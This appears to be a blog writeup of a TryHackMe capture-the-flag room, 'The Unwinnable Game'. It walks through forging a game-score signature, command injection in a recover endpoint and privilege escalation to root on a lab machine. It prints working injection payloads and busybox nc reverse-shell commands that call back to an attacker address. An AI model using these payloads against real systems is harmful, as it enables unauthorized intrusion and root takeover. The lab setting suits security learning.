---
layout: default
title: "TryHackMe (AoC 2026 - SQ1): The Unwinnable Game Writeup"
date: 2026-12-08 12:00:00 +0100
categories: [CTF, TryHackMe]
tags: [API, code_analysis, enumeration]
---

# The Unwinnable Game (Easy) - TryHackMe (AoC 2026 Side Quest) Walkthrough

The Unwinnable Game is an easy side quest room available on [TryHackMe](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) for AoC 2026. The machine requires a basic understanding of API, source code inspection (Bash, Python, JavaScript) and filesystem enumeration.

# Enumeration

I started the enumeration phase with a network port scan using `rustscan`.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ export TARGET=10.113.159.247
                                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ rustscan -a $TARGET -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned ports so fast, even my computer was surprised.

[~] The config file is expected to be at "/home/giu/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.113.159.247:31337
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A" on ip 10.113.159.247
...

PORT      STATE SERVICE REASON         VERSION
31337/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.9 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
|_http-title: Cypher Creek Ransom Portal
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
...
```

## HTTP (31337)

The web application hosts a simple unwinnable game.

![image.png](/assets/images/thm-unwinnable-game/image.png)

I inspected the page source code and discovered a custom JavaScript file with a `submbitScore` function.

![image.png](/assets/images/thm-unwinnable-game/image%201.png)

The function used an hardcoded secret to generate the final signature. To generate the signature, I simply used the web browser console calling the defined function with an high score value.

![image.png](/assets/images/thm-unwinnable-game/ad015d67-a144-4642-b2bf-1065606d15cf.png)

I crafted the same POST request contained in the JS file and received a winning response.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl -X POST http://$TARGET:31337/api/score -H "Content-Type: application/json" -L --data '{"score": 100, "sig": "ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9"}'
{"message":"That's... not supposed to happen.","ok":true,"won":true}
```

With such a response, I realized that the server API was blindly trusting user crafted requests.

# Exploitation

To exploit that vulnerability, I called the function from the JS file to send the request directly from the browser console, using again an high score value.

![image.png](/assets/images/thm-unwinnable-game/image%202.png)

The browser redirected me to the first flag page.

![image.png](/assets/images/thm-unwinnable-game/image%203.png)

The page also contained a file recovery functionality. I intercepted the http request and replayed it with `curl`.

After playing around with the `household` parameter, I discovered an interesting error message.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl -X POST http://$TARGET:31337/api/recover --data 'household="' --cookie 'session=eyJ3b24iOnRydWV9.axhUcA.qHCJeQPLZx96A_439fyLpDJSKBk'

{"output":"Command '/opt/cypher-stream/recover.sh \"' returned non-zero exit status 2."}
```

The web server was using a bash script to execute the search. I crafted a simple payload to check for command execution.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl -X POST http://$TARGET:31337/api/recover --data 'household=$(whoami)' --cookie 'session=eyJ3b24iOnRydWV9.axhUcA.qHCJeQPLZx96A_439fyLpDJSKBk'
{"output":"[recover] searching the Cypher Stream for 'relay'...\n[recover] no bundle for 'relay' in the stream.\n[recover] check the household name and try again.\n"}
```

The server successfully executed the command from my payload.

# Initial Access

After starting a local listener, I sent a reverse shell payload and gained a first access on the target machine.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl -X POST http://$TARGET:31337/api/recover --data 'household=$(busybox nc 192.168.130.105 4444 -e sh)' --cookie 'session=eyJ3b24iOnRydWV9.axhUcA.qHCJeQPLZx96A_439fyLpDJSKBk'
```

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ nc -nvlp 4444
listening on [any] 4444 ...
connect to [192.168.130.105] from (UNKNOWN) [10.113.159.247] 43480
whoami
relay
```

I stabilized the shell and got the first user flag.

```
relay@tryhackme-2404:~/relay-app$ cd /home/relay/
relay@tryhackme-2404:~$ ls
relay-app  user.txt  venv
relay@tryhackme-2404:~$ cat user.txt 
THM{REDACTED}
```

After a little bit of searching, I also discovered another flag in `/opt` directory.

```
relay@tryhackme-2404:~$ cd /opt/
relay@tryhackme-2404:/opt$ ls
cypher-stream
relay@tryhackme-2404:/opt$ cd cypher-stream/
relay@tryhackme-2404:/opt/cypher-stream$ ls -la
total 28
drwxr-x--- 3 relay relay 4096 Nov  5 12:07 .
drwxr-xr-x 3 root  root  4096 Sep 29 05:48 ..
-rwxr-x--- 1 relay relay   40 Nov  5 12:07 flag_enum.txt
-rwxr-x--- 1 relay relay  730 Sep 29 06:54 keygen.py
drwxr-x--- 2 relay relay 4096 Sep 29 05:48 queue
-rwxr-x--- 1 relay relay  876 Oct 26 18:13 recover.sh
-rw-r--r-- 1 root  root  1087 Sep 29 06:54 relay-maintenance-runner.py
relay@tryhackme-2404:/opt/cypher-stream$ cat flag_enum.txt 
THM{REDACTED}
```

# PrivEsc

## Operator

Inside the `/cypher-stream` directory I found two interesting scripts.

The first one printed, according to its variable name, the `operator` user password.

```
relay@tryhackme-2404:/opt/cypher-stream$ cat keygen.py 
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
    
relay@tryhackme-2404:/opt/cypher-stream$ python3 keygen.py 
88986b5ea2e6d9c5
```

The other one simply executed scripts from the `/maintenance` directory in `operator` home folder belonging to `operator` user himself. 

```
relay@tryhackme-2404:/opt/cypher-stream$ cat relay-maintenance-runner.py 
#!/usr/bin/env python3
"""
Relay maintenance runner.

The operator account is not trusted with sudo. Anything operator needs
done that requires root gets dropped in their maintenance directory
instead and actioned on the next pass.
"""
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid

def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass

if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

I tried to use the leaked password and got a shell as `operator` user.

```
relay@tryhackme-2404:/opt/cypher-stream$ su operator
Password: 
operator@tryhackme-2404:/opt/cypher-stream$ cd /home/operator/
operator@tryhackme-2404:~$ ls
README  maintenance  operator.txt
operator@tryhackme-2404:~$ cat operator.txt 
THM{same_recipe_every_time}
```

## Root

Inside the `README` file I found an interesting message.

```
operator@tryhackme-2404:~$ cat README 
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

The message was probably referring to the previous script found in `/cypher-stream` folder. I simply put a reverse shell payload into a file created in `/maintenance` directory and got a root shell.

```
operator@tryhackme-2404:~/maintenance$ echo 'busybox nc 192.168.130.105 4445 -e sh' > script.sh
operator@tryhackme-2404:~/maintenance$ cat script.sh 
busybox nc 192.168.130.105 4445 -e sh
```

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ nc -nvlp 4445
listening on [any] 4445 ...
connect to [192.168.130.105] from (UNKNOWN) [10.113.159.247] 39104
whoami
root
cd /root
ls
callback.conf
root.txt
snap
cat root.txt
THM{REDACTED}
```